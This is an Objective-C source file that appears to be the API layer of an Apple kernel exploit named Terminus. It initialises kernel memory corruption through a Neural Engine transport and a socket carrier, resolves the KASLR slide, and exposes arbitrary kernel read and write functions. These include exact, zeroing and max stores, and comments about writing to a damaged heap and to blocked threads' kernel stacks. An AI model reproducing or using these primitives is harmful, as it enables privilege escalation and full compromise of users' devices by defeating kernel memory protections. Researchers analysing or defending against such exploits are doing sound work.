#import "krw_internal.h"

#import <mach/mach_time.h>

extern void KRWSetKASLRROnly(BOOL enabled);

static KRWContext *gContext;
static krw_log_block_t gLogger;
static NSString *gLastError = @"";
static const NSTimeInterval KRWDeinitQuiesceTimeout = 180.0;

static NSRecursiveLock *GlobalLock(void) {
    static NSRecursiveLock *lock;
    static dispatch_once_t onceToken;
    dispatch_once(&onceToken, ^{
        lock = [NSRecursiveLock new];
        lock.name = @"Terminus.krw";
    });
    return lock;
}

static BOOL IsCanonicalKernelAddress(uint64_t address) {
    // Accept real kernel logical addresses carrying an MTE tag in bits 59:56.
    // The unmodified tagged address is passed to the primitive.
    uint64_t normalized = address | 0x0f00000000000000ULL;
    return (normalized & 0xffff800000000000ULL) ==
        0xffff800000000000ULL;
}

static NSString *Hex64(uint64_t value) {
    return [NSString stringWithFormat:@"0x%016llx", value];
}

static uint64_t ElapsedMilliseconds(uint64_t startTicks) {
    if (!startTicks) return 0;
    static mach_timebase_info_data_t timebase;
    static dispatch_once_t onceToken;
    dispatch_once(&onceToken, ^{
        mach_timebase_info(&timebase);
    });
    uint64_t elapsedTicks = mach_absolute_time() - startTicks;
    __uint128_t nanoseconds = (__uint128_t)elapsedTicks * timebase.numer /
        timebase.denom;
    return (uint64_t)(nanoseconds / 1000000ULL);
}

static int SetError(KRWStatus status, NSString *message) {
    gLastError = [message copy] ?: @"unknown KRW error";
    if (gContext) {
        [gContext recordAPIEvent:[NSString stringWithFormat:
            @"KRW_API FAIL status=%ld %@", (long)status, gLastError]];
    } else if (gLogger) {
        gLogger(gLastError);
    }
    return (int)status;
}

static int ValidateBuffer(uint64_t address,
                          const void *buffer,
                          size_t size,
                          NSString *operation) {
    if (!gContext.ready) {
        return SetError(KRWStatusNotReady, @"KRW is not initialized");
    }
    if (size == 0) return KRWStatusOK;
    if (!buffer) {
        return SetError(KRWStatusInvalidArgument,
            [NSString stringWithFormat:@"%@ buffer is null", operation]);
    }

    uint64_t end = 0;
    if (!IsCanonicalKernelAddress(address) ||
        __builtin_add_overflow(address, (uint64_t)size - 1, &end) ||
        !IsCanonicalKernelAddress(end)) {
        return SetError(KRWStatusOutOfRange,
            [NSString stringWithFormat:
                @"%@ range %@+0x%zx is not canonical kernel memory",
                operation, Hex64(address), size]);
    }
    return KRWStatusOK;
}

static int RunProofLocked(void) {
    if (!gContext.ready) {
        return SetError(KRWStatusNotReady, @"probe requested before init");
    }

    NSError *proofError = nil;
    BOOL bulkProof = gContext.prefersBulkProof;
    if (bulkProof) {
        [gContext recordAPIEvent:@"KRW_API PROOF_BULK BEGIN"];
    }

    BOOL proofPassed = bulkProof ?
            [gContext runBulkProbeWithError:&proofError] :
            [gContext runProofWithError:&proofError];
    if (bulkProof && proofPassed) {
        [gContext recordAPIEvent:@"KRW_API PROOF_BULK END"];
    }
    if (!proofPassed) {
        NSString *message = proofError.localizedDescription ?:
            @"KRW proof failed";
        return SetError(KRWStatusVerificationFailed,
            message.length ? message : gContext.lastError);
    }

    gLastError = @"";
    [gContext recordAPIEvent:@"KRW_API PROBE PASS"];
    return KRWStatusOK;
}

static int RunStableAPIRegressionLocked(void) {
    KRWInfo info = krw_info();
    const uint64_t requiredCapabilities =
        KRWCapabilityArbitraryMappedRead |
        KRWCapabilityArbitraryMappedWrite |
        KRWCapabilityPersistentLifecycle;
    if (![gContext isStableSocketCarrierActive] ||
        (info.capabilities & requiredCapabilities) != requiredCapabilities ||
        info.sourceGuardSize != 0 ||
        !info.reversibleScratchBase ||
        info.reversibleScratchSize < sizeof(uint64_t)) {
        return SetError(KRWStatusVerificationFailed,
            @"stable API regression has no verified scratch or socket carrier");
    }
    uint64_t address = info.reversibleScratchBase;
    uint64_t baseline = 0, observed = 0;
    int status = krw_kreadbuf(address, &baseline, sizeof(baseline));
    if (status != KRWStatusOK) return status;
    uint64_t changed = baseline ^ UINT64_C(0x0101010101010101);
    BOOL needsRestore = YES;
    NSString *failure = nil;
    status = krw_kwritebuf(address, &changed, sizeof(changed));
    if (status != KRWStatusOK) {
        failure = krw_last_error();
    } else {
        status = krw_kreadbuf(address, &observed, sizeof(observed));
        if (status != KRWStatusOK || observed != changed) {
            failure = status == KRWStatusOK ?
                @"stable API kernel write readback differed" : krw_last_error();
        }
    }
    if (!failure) {
        status = krw_kwritebuf(address, &baseline, sizeof(baseline));
        if (status != KRWStatusOK) {
            failure = krw_last_error();
        } else {
            status = krw_kreadbuf(address, &observed, sizeof(observed));
            if (status != KRWStatusOK || observed != baseline) {
                failure = status == KRWStatusOK ?
                    @"stable API kernel restore readback differed" :
                    krw_last_error();
            } else {
                needsRestore = NO;
            }
        }
    }
    if (!failure) {
        for (unsigned iteration = 0; iteration < 128; ++iteration) {
            status = krw_kreadbuf(address, &observed, sizeof(observed));
            if (status != KRWStatusOK || observed != baseline) {
                failure = [NSString stringWithFormat:
                    @"stable API repeated kernel read failed at %u: %@",
                    iteration, status == KRWStatusOK ? @"mismatch" :
                    krw_last_error()];
                break;
            }
        }
    }
    if (needsRestore) {
        int restoreStatus = krw_kwritebuf(address, &baseline,
                                         sizeof(baseline));
        uint64_t restored = 0;
        BOOL clean = restoreStatus == KRWStatusOK &&
            krw_kreadbuf(address, &restored, sizeof(restored)) ==
                KRWStatusOK && restored == baseline;
        [gContext recordAPIEvent:[NSString stringWithFormat:
            @"KRW_API SOCKET_REGRESSION recovery_restored=%d", clean]];
        if (!clean) {
            return SetError(KRWStatusVerificationFailed,
                @"stable API scratch restore failed");
        }
    }
    if (failure) return SetError(KRWStatusVerificationFailed, failure);
    [gContext recordAPIEvent:[NSString stringWithFormat:
        @"KRW_API SOCKET_REGRESSION PASS profile=%@ scratch=%@ read=1 write_restore=1 repeated_reads=128 ane_per_operation=0 mutex_poisoned=0",
        gContext.profileIdentifier, Hex64(address)]];
    return KRWStatusOK;
}

int krw_init(krw_log_block_t logger) {
    uint64_t start = mach_absolute_time();
    NSRecursiveLock *lock = GlobalLock();
    [lock lock];
    @try {
        if (logger) gLogger = [logger copy];
        if (!gContext) {
            gContext = [[KRWContext alloc] initWithLogger:gLogger];
        }

        NSError *error = nil;
        if (![gContext initializeWithError:&error]) {
            return SetError(KRWStatusPrimitiveFailed,
                error.localizedDescription ?: gContext.lastError);
        }
        if (gContext.staged) {
            gLastError = @"slide cached; invoke init again on this boot";
            [gContext recordAPIEvent:[NSString stringWithFormat:
                @"KRW_API INIT staged elapsed_ms=%llu",
                ElapsedMilliseconds(start)]];
            return KRWStatusSlideStaged;
        }
        if (!gContext.ready) {
            return SetError(KRWStatusNotReady,
                            @"KRW initialization returned not-ready");
        }

        if ([NSProcessInfo.processInfo.arguments containsObject:@"--krw-proof"]) {
            int proofStatus = RunProofLocked();
            if (proofStatus != KRWStatusOK) return proofStatus;
        }
        if ([NSProcessInfo.processInfo.arguments
                containsObject:@"--fast-bulk-rw-proof"]) {
            NSError *bulkError = nil;
            if (![gContext runBulkProbeWithError:&bulkError]) {
                return SetError(KRWStatusVerificationFailed,
                    bulkError.localizedDescription ?: gContext.lastError);
            }
            [gContext recordAPIEvent:@"KRW_API BULK_PROBE PASS"];
        }
        if ([gContext supportsStableSocketCarrier]) {
            NSError *carrierError = nil;
            if (![gContext openStableSocketCarrierWithError:&carrierError]) {
                return SetError(KRWStatusVerificationFailed,
                    carrierError.localizedDescription ?: gContext.lastError);
            }
            if (![gContext quiesceTransportWithTimeout:
                    KRWDeinitQuiesceTimeout error:&carrierError]) {
                NSError *closeError = nil;
                [gContext closeStableSocketCarrierWithError:&closeError];
                return SetError(KRWStatusPrimitiveFailed,
                    [NSString stringWithFormat:@"ANE stop failed: %@; socket cleanup: %@",
                    carrierError.localizedDescription ?: @"unknown",
                    closeError.localizedDescription ?: @"complete"]);
            }
            [gContext markStableSocketCarrierANEStopped];
            [gContext recordAPIEvent:
                @"KRW_API SOCKET_CARRIER ready ane_stopped=1"];
        }
        gLastError = @"";
        [gContext recordAPIEvent:[NSString stringWithFormat:
            @"KRW_API INIT ready slide=%@ base=%@ capabilities=0x%llx elapsed_ms=%llu",
            Hex64(gContext.slide), Hex64(gContext.runtimeKernelBase),
            (unsigned long long)gContext.capabilities,
            ElapsedMilliseconds(start)]];
        return KRWStatusOK;
    } @finally {
        [lock unlock];
    }
}

void krw_set_kaslr_only(BOOL enabled) {
    KRWSetKASLRROnly(enabled);
}

int krw_deinit(void) {
    NSRecursiveLock *lock = GlobalLock();
    [lock lock];
    @try {
        if (gContext) {
            [gContext recordAPIEvent:@"KRW_API DEINIT BEGIN"];
            if (gContext.isBulkReadSessionActive) {
                NSError *bulkError = nil;
                if (![gContext endBulkReadSessionWithError:&bulkError]) {
                    return SetError(KRWStatusPrimitiveFailed,
                        [NSString stringWithFormat:
                            @"bulk cleanup before deinit failed: %@",
                            bulkError.localizedDescription ?:
                                @"cache-pointer cleanup failed"]);
                }
            }
            NSError *quiesceError = nil;
            if (![gContext
                    quiesceTransportWithTimeout:KRWDeinitQuiesceTimeout
                                          error:&quiesceError]) {
                return SetError(KRWStatusPrimitiveFailed,
                    [NSString stringWithFormat:
                        @"transport quiesce before deinit failed: %@",
                        quiesceError.localizedDescription ?:
                            @"ANE unload drain failed"]);
            }
            [gContext recordAPIEvent:
                @"KRW_API DEINIT transport_quiesced=1"];
            NSError *error = nil;
            if (![gContext teardownWithError:&error]) {
                return SetError(KRWStatusPrimitiveFailed,
                    error.localizedDescription ?: @"KRW teardown failed");
            }
            gContext.ready = NO;
        }
        gContext = nil;
        gLogger = nil;
        gLastError = @"";
        return KRWStatusOK;
    } @finally {
        [lock unlock];
    }
}

int krw_kreadbuf(uint64_t address, void *output, size_t size) {
    uint64_t start = mach_absolute_time();
    NSRecursiveLock *lock = GlobalLock();
    [lock lock];
    @try {
        int status = ValidateBuffer(address, output, size, @"kreadbuf");
        if (status != KRWStatusOK || size == 0) return status;
        if ([gContext supportsStableSocketCarrier]) {
            if (![gContext isStableSocketCarrierActive]) {
                return SetError(KRWStatusNotReady,
                    @"stable socket carrier is not ready for kreadbuf");
            }
            NSError *socketError = nil;
            if (![gContext socketCarrierReadAtAddress:address output:output
                                                 size:size error:&socketError]) {
                return SetError(KRWStatusPrimitiveFailed,
                    socketError.localizedDescription ?: @"socket read failed");
            }
            gLastError = @"";
            [gContext recordAPIEvent:[NSString stringWithFormat:
                @"KRW_API kreadbuf PASS address=%@ size=0x%zx route=socket ane_per_operation=0 elapsed_ms=%llu",
                Hex64(address), size, ElapsedMilliseconds(start)]];
            return KRWStatusOK;
        }
        if (!(gContext.capabilities & KRWCapabilityArbitraryMappedRead)) {
            return SetError(KRWStatusNotReady,
                @"kreadbuf is unavailable: this profile has no sealed "
                @"arbitrary-read carrier");
        }

        NSError *error = nil;
        BOOL bulkRoute = gContext.isBulkReadSessionActive;
        BOOL readOK = bulkRoute ?
            [gContext bulkReadAtAddress:address output:output
                                   size:size error:&error] :
            [gContext cleanReadAtAddress:address output:output
                                    size:size error:&error];
        if (!readOK) {
            return SetError(KRWStatusPrimitiveFailed,
                [NSString stringWithFormat:@"kreadbuf %@ failed: %@",
                    Hex64(address),
                    error.localizedDescription ?: gContext.lastError]);
        }
        gLastError = @"";
        [gContext recordAPIEvent:[NSString stringWithFormat:
            @"KRW_API kreadbuf PASS address=%@ size=0x%zx route=%@ elapsed_ms=%llu",
            Hex64(address), size, bulkRoute ? @"ack-cache" : @"sealed-read",
            ElapsedMilliseconds(start)]];
        return KRWStatusOK;
    } @finally {
        [lock unlock];
    }
}

int krw_kread_bulk_session_begin(void) {
    uint64_t start = mach_absolute_time();
    NSRecursiveLock *lock = GlobalLock();
    [lock lock];
    @try {
        if (!gContext.ready) {
            return SetError(KRWStatusNotReady,
                @"bulk session requested before KRW initialization");
        }
        if ([gContext supportsStableSocketCarrier]) {
            return SetError(KRWStatusInvalidArgument,
                @"bulk ANE session is unavailable after socket carrier setup");
        }
        NSError *error = nil;
        if (![gContext beginBulkReadSessionWithError:&error]) {
            return SetError(KRWStatusPrimitiveFailed,
                error.localizedDescription ?: @"bulk session begin failed");
        }
        gLastError = @"";
        [gContext recordAPIEvent:[NSString stringWithFormat:
            @"KRW_API bulk_session_begin PASS elapsed_ms=%llu",
            ElapsedMilliseconds(start)]];
        // From here on the transport runs hot in the pipeline: silence the
        // per-event formatting so the damaged heap is not asked for strings.
        [gContext setSuppressLogging:YES];
        return KRWStatusOK;
    } @finally {
        [lock unlock];
    }
}

int krw_kread_bulk_session_end(void) {
    uint64_t start = mach_absolute_time();
    NSRecursiveLock *lock = GlobalLock();
    [lock lock];
    @try {
        if (!gContext) {
            return SetError(KRWStatusNotReady,
                @"bulk cleanup requested without a context");
        }
        NSError *error = nil;
        if (![gContext endBulkReadSessionWithError:&error]) {
            return SetError(KRWStatusPrimitiveFailed,
                error.localizedDescription ?: @"bulk session cleanup failed");
        }
        gLastError = @"";
        [gContext recordAPIEvent:[NSString stringWithFormat:
            @"KRW_API bulk_session_end PASS elapsed_ms=%llu",
            ElapsedMilliseconds(start)]];
        return KRWStatusOK;
    } @finally {
        [lock unlock];
    }
}

// Atomic unsigned-max store through the sealed carrier.  Safe on live fields
// whose new value is numerically greater than the current one, because the
// carrier never transiently clears the target.
int krw_kmax64(uint64_t address, uint64_t value) {
    uint64_t start = mach_absolute_time();
    NSRecursiveLock *lock = GlobalLock();
    [lock lock];
    @try {
        if (!gContext.ready) {
            return SetError(KRWStatusNotReady, @"kmax64 before krw_init");
        }
        if ([gContext supportsStableSocketCarrier]) {
            return SetError(KRWStatusInvalidArgument,
                @"atomic kmax64 is unavailable after ANE stops");
        }
        NSError *error = nil;
        if (![gContext write64MaxAtAddress:address value:value
                                loadResult:NULL error:&error]) {
            return SetError(KRWStatusPrimitiveFailed,
                [NSString stringWithFormat:@"kmax64 %@ failed: %@",
                    Hex64(address),
                    error.localizedDescription ?: gContext.lastError]);
        }
        gLastError = @"";
        [gContext recordAPIEvent:[NSString stringWithFormat:
            @"KRW_API kmax64 PASS address=%@ value=%@ elapsed_ms=%llu",
            Hex64(address), Hex64(value), ElapsedMilliseconds(start)]];
        return KRWStatusOK;
    } @finally {
        [lock unlock];
    }
}

// Exact zero store through the sealed zero carrier.  Used when a kernel bit
// must be cleared (the max carrier can only add bits) and the field's
// neighbours are known to be reconstructible or irrelevant.
int krw_kzero64(uint64_t address) {
    uint64_t start = mach_absolute_time();
    NSRecursiveLock *lock = GlobalLock();
    [lock lock];
    @try {
        if (!gContext.ready) {
            return SetError(KRWStatusNotReady, @"kzero64 before krw_init");
        }
        if ([gContext supportsStableSocketCarrier]) {
            uint64_t zero = 0;
            return krw_kwritebuf(address, &zero, sizeof(zero));
        }
        NSError *error = nil;
        if (![gContext zero64AtAddress:address error:&error]) {
            return SetError(KRWStatusPrimitiveFailed,
                [NSString stringWithFormat:@"kzero64 %@ failed: %@",
                    Hex64(address),
                    error.localizedDescription ?: gContext.lastError]);
        }
        gLastError = @"";
        [gContext recordAPIEvent:[NSString stringWithFormat:
            @"KRW_API kzero64 PASS address=%@ elapsed_ms=%llu",
            Hex64(address), ElapsedMilliseconds(start)]];
        return KRWStatusOK;
    } @finally {
        [lock unlock];
    }
}

// Exact aligned-qword store through the sealed carrier, without the
// target read-back that the observed routes perform.  Used for targets whose
// read path is unavailable (e.g. a blocked thread's kernel stack) while the
// owner is quiescent.
int krw_kwrite64_exact(uint64_t address, uint64_t value) {
    uint64_t start = mach_absolute_time();
    NSRecursiveLock *lock = GlobalLock();
    [lock lock];
    @try {
        if (!gContext.ready) {
            return SetError(KRWStatusNotReady, @"kwrite64_exact before krw_init");
        }
        if ([gContext supportsStableSocketCarrier]) {
            return krw_kwritebuf(address, &value, sizeof(value));
        }
        NSError *error = nil;
        if (![gContext write64ExactAtAddress:address value:value error:&error]) {
            return SetError(KRWStatusPrimitiveFailed,
                [NSString stringWithFormat:@"kwrite64_exact %@ failed: %@",
                    Hex64(address),
                    error.localizedDescription ?: gContext.lastError]);
        }
        gLastError = @"";
        [gContext recordAPIEvent:[NSString stringWithFormat:
            @"KRW_API kwrite64_exact PASS address=%@ value=%@ elapsed_ms=%llu",
            Hex64(address), Hex64(value), ElapsedMilliseconds(start)]];
        return KRWStatusOK;
    } @finally {
        [lock unlock];
    }
}

int krw_transport_quiesce(uint32_t timeout_ms) {
    NSRecursiveLock *lock = GlobalLock();
    [lock lock];
    @try {
        if (!gContext) {
            return SetError(KRWStatusNotReady,
                @"transport quiesce requested without a context");
        }
        NSError *error = nil;
        NSTimeInterval timeout = (NSTimeInterval)timeout_ms / 1000.0;
        if (![gContext quiesceTransportWithTimeout:timeout error:&error]) {
            return SetError(KRWStatusPrimitiveFailed,
                error.localizedDescription ?: @"ANE unload drain failed");
        }
        gLastError = @"";
        return KRWStatusOK;
    } @finally {
        [lock unlock];
    }
}

int krw_kwrite64_observed(uint64_t address, uint64_t value) {
    uint64_t start = mach_absolute_time();
    NSRecursiveLock *lock = GlobalLock();
    [lock lock];
    @try {
        int status = ValidateBuffer(address, &value, sizeof(value),
                                    @"kwrite64_observed");
        if (status != KRWStatusOK) return status;
        if ((address & 7) != 0) {
            return SetError(KRWStatusInvalidArgument,
                @"kwrite64_observed requires an aligned qword");
        }
        if (!gContext.isBulkReadSessionActive) {
            return SetError(KRWStatusNotReady,
                @"kwrite64_observed requires an open bulk session");
        }
        NSError *error = nil;
        if (![gContext observedWrite64AtAddress:address value:value
                                          error:&error]) {
            return SetError(KRWStatusPrimitiveFailed,
                [NSString stringWithFormat:
                    @"kwrite64_observed %@ failed: %@", Hex64(address),
                    error.localizedDescription ?: gContext.lastError]);
        }
        gLastError = @"";
        [gContext recordAPIEvent:[NSString stringWithFormat:
            @"KRW_API kwrite64_observed PASS address=%@ elapsed_ms=%llu",
            Hex64(address), ElapsedMilliseconds(start)]];
        return KRWStatusOK;
    } @finally {
        [lock unlock];
    }
}

int krw_kwritebuf(uint64_t address, const void *input, size_t size) {
    uint64_t start = mach_absolute_time();
    NSRecursiveLock *lock = GlobalLock();
    [lock lock];
    @try {
        int status = ValidateBuffer(address, input, size, @"kwritebuf");
        if (status != KRWStatusOK || size == 0) return status;
        if ([gContext supportsStableSocketCarrier]) {
            if (![gContext isStableSocketCarrierActive]) {
                return SetError(KRWStatusNotReady,
                    @"stable socket carrier is not ready for kwritebuf");
            }
            NSError *socketError = nil;
            if (![gContext socketCarrierWriteAtAddress:address input:input
                                                  size:size error:&socketError]) {
                return SetError(KRWStatusPrimitiveFailed,
                    socketError.localizedDescription ?: @"socket write failed");
            }
            gLastError = @"";
            [gContext recordAPIEvent:[NSString stringWithFormat:
                @"KRW_API kwritebuf PASS address=%@ size=0x%zx route=socket ane_per_operation=0 neighbors_restored=1 elapsed_ms=%llu",
                Hex64(address), size, ElapsedMilliseconds(start)]];
            return KRWStatusOK;
        }
        if (!(gContext.capabilities & KRWCapabilityArbitraryMappedWrite)) {
            return SetError(KRWStatusNotReady,
                @"kwritebuf is unavailable: this profile has no sealed "
                @"arbitrary-write carrier");
        }

        NSError *error = nil;
        BOOL bulkRoute = gContext.isBulkReadSessionActive;
        BOOL written = bulkRoute ?
            [gContext observedWriteBufferAtAddress:address input:input
                                              size:size error:&error] :
            [gContext cleanWriteAtAddress:address input:input
                                     size:size error:&error];
        if (!written) {
            return SetError(KRWStatusPrimitiveFailed,
                [NSString stringWithFormat:@"kwritebuf %@ failed: %@",
                    Hex64(address),
                    error.localizedDescription ?: gContext.lastError]);
        }
        gLastError = @"";
        BOOL transientZero =
            (gContext.capabilities & KRWCapabilityTransientZeroWrite) != 0;
        [gContext recordAPIEvent:[NSString stringWithFormat:
            @"KRW_API kwritebuf PASS address=%@ size=0x%zx route=%@ transient_zero=%d neighbors_restored=1 elapsed_ms=%llu",
            Hex64(address), size,
            bulkRoute ? @"observed-cache" : @"sealed-exact",
            transientZero, ElapsedMilliseconds(start)]];
        return KRWStatusOK;
    } @finally {
        [lock unlock];
    }
}

BOOL krw_is_ready(void) {
    NSRecursiveLock *lock = GlobalLock();
    [lock lock];
    @try {
        return gContext.ready;
    } @finally {
        [lock unlock];
    }
}

KRWInfo krw_info(void) {
    NSRecursiveLock *lock = GlobalLock();
    [lock lock];
    @try {
        KRWInfo info = {0};
        if (!gContext.ready) {
            /* KASLR-only returns KRWStatusSlideStaged before KRW setup.
             * The slide/base are already resolved, so surface them without
             * claiming any KRW capability. */
            if (gContext.slide != 0) {
                info.kernelSlide = gContext.slide;
                info.kernelBase = gContext.runtimeKernelBase;
            }
            return info;
        }
        info.kernelSlide = gContext.slide;
        info.kernelBase = gContext.runtimeKernelBase;
        info.capabilities = gContext.capabilities;
        if (info.capabilities & KRWCapabilityArbitraryMappedRead) {
            info.readableBase = 0xffff800000000000ULL;
            info.readableSize = 0x00007fffffffffffULL;
            info.primitiveReadSize = sizeof(uint64_t);
            info.sourceGuardSize = [gContext isStableSocketCarrierActive] ?
                0 : 0x30;
            info.bulkReadWindowSize = gContext.bulkReadWindowSize;
            if (info.capabilities & KRWCapabilityArbitraryMappedWrite) {
                info.reversibleScratchBase =
                    gContext.reversibleScratchBase;
                info.reversibleScratchSize =
                    gContext.reversibleScratchSize;
            }
        }
        return info;
    } @finally {
        [lock unlock];
    }
}

NSString *krw_last_error(void) {
    NSRecursiveLock *lock = GlobalLock();
    [lock lock];
    @try {
        return [gLastError copy] ?: @"";
    } @finally {
        [lock unlock];
    }
}

int krw_run_probe(void) {
    NSRecursiveLock *lock = GlobalLock();
    [lock lock];
    @try {
        return gContext && [gContext supportsStableSocketCarrier] ?
            RunStableAPIRegressionLocked() : RunProofLocked();
    } @finally {
        [lock unlock];
    }
}

int krw_run_bulk_probe(void) {
    NSRecursiveLock *lock = GlobalLock();
    [lock lock];
    @try {
        if (!gContext.ready) {
            return SetError(KRWStatusNotReady,
                @"bulk probe requested before init");
        }
        if ([gContext supportsStableSocketCarrier]) {
            return SetError(KRWStatusInvalidArgument,
                @"bulk ANE probe is unavailable after socket carrier setup");
        }
        NSError *error = nil;
        if (![gContext runBulkProbeWithError:&error]) {
            return SetError(KRWStatusVerificationFailed,
                error.localizedDescription ?: gContext.lastError);
        }
        gLastError = @"";
        return KRWStatusOK;
    } @finally {
        [lock unlock];
    }
}
